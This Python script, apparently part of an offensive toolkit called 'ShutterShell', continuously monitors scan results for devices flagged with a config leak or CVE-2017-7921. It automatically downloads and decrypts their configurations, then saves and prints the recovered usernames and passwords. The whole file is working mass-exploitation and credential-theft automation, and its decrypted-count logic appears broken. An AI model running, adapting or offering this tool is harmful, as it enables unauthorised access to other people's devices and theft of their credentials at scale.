#!/usr/bin/env python3
"""
ShutterShell Auto-Extract
Automatically extracts configs from scan results as they're found.
Monitors results.csv and runs extraction on new targets.
"""
import csv
import os
import sys
import time
from extract_configs import extract_config, config_decryptor


def load_extracted(output_dir):
    """Load list of already extracted IPs."""
    extracted = set()
    csv_path = os.path.join(output_dir, 'extracted_configs.csv')
    if os.path.exists(csv_path):
        with open(csv_path, 'r') as f:
            reader = csv.reader(f)
            next(reader, None)  # Skip header
            for row in reader:
                if len(row) >= 2:
                    extracted.add(f"{row[0]}:{row[1]}")
    return extracted


def append_result(output_dir, result):
    """Append a single result to the CSV."""
    csv_path = os.path.join(output_dir, 'extracted_configs.csv')
    with open(csv_path, 'a', newline='') as f:
        writer = csv.writer(f)
        writer.writerow([result['ip'], result['port'], result['status'],
                        result['username'], result['password']])

    # Save config file if downloaded
    if result['config_file']:
        configs_dir = os.path.join(output_dir, 'configs')
        os.makedirs(configs_dir, exist_ok=True)
        filename = f"{result['ip']}-{result['port']}-config.bin"
        filepath = os.path.join(configs_dir, filename)
        with open(filepath, 'wb') as f:
            f.write(result['config_file'])


def get_vulnerable_targets(results_csv):
    """Parse results.csv and return config leak targets."""
    targets = []
    if not os.path.exists(results_csv):
        return targets

    with open(results_csv, 'r') as f:
        reader = csv.reader(f)
        for row in reader:
            if len(row) >= 6:
                ip, port = row[0], row[1]
                vul = row[5] if len(row) > 5 else ''
                if 'config-leak' in vul or 'cve-2017-7921' in vul:
                    targets.append((ip, port))

    return list(set(targets))


def main():
    import argparse

    parser = argparse.ArgumentParser(
        description='ShutterShell Auto-Extract - Monitor and auto-extract configs',
        formatter_class=argparse.RawDescriptionHelpFormatter
    )
    parser.add_argument('-i', '--input', required=True, help='Scan results.csv to monitor')
    parser.add_argument('-o', '--output', default='auto_extracted', help='Output directory')
    parser.add_argument('-t', '--timeout', type=int, default=5, help='Request timeout')
    parser.add_argument('--interval', type=int, default=30, help='Check interval in seconds')
    parser.add_argument('--once', action='store_true', help='Run once and exit')

    args = parser.parse_args()

    os.makedirs(args.output, exist_ok=True)

    # Initialize extracted CSV with header if not exists
    csv_path = os.path.join(args.output, 'extracted_configs.csv')
    if not os.path.exists(csv_path):
        with open(csv_path, 'w', newline='') as f:
            writer = csv.writer(f)
            writer.writerow(['ip', 'port', 'status', 'username', 'password'])

    print(f"""
╔══════════════════════════════════════════════════════════╗
║           ShutterShell Auto-Extract                     ║
╠══════════════════════════════════════════════════════════╣
║  Monitoring: {args.input:<42}║
║  Output:     {args.output:<42}║
║  Interval:   {args.interval}s{' '*(40-len(str(args.interval)))}║
╚══════════════════════════════════════════════════════════╝
""")

    try:
        while True:
            # Get current targets from scan results
            targets = get_vulnerable_targets(args.input)
            extracted = load_extracted(args.output)

            # Find new targets
            new_targets = [(ip, port) for ip, port in targets
                          if f"{ip}:{port}" not in extracted]

            if new_targets:
                print(f"[{time.strftime('%H:%M:%S')}] Found {len(new_targets)} new targets")

                for ip, port in new_targets:
                    key = f"{ip}:{port}"
                    print(f"  → Extracting {ip}:{port}...", end=' ')
                    sys.stdout.flush()

                    result = extract_config(ip, port, args.timeout)
                    append_result(args.output, result)

                    if result['status'] == 'decrypted':
                        print(f"✓ {result['username']}:{result['password']}")
                    elif result['status'] == 'config_downloaded':
                        print("~ config downloaded")
                    else:
                        print("✗ failed")

                    # Mark as extracted even if failed (to avoid retrying)
                    extracted.add(key)

            # Print status
            total = len(targets)
            done = len(extracted)
            decrypted = sum(1 for k in extracted
                          if any(r['status'] == 'decrypted'
                                for r in [{'ip': k.split(':')[0], 'port': k.split(':')[1]}]))
            print(f"\r[{time.strftime('%H:%M:%S')}] Targets: {total} | Extracted: {done} | Decrypted: {decrypted}   ", end='')

            if args.once:
                break

            time.sleep(args.interval)

    except KeyboardInterrupt:
        print(f"\n\n[{time.strftime('%H:%M:%S')}] Stopped. Results saved to {args.output}/")


if __name__ == '__main__':
    main()
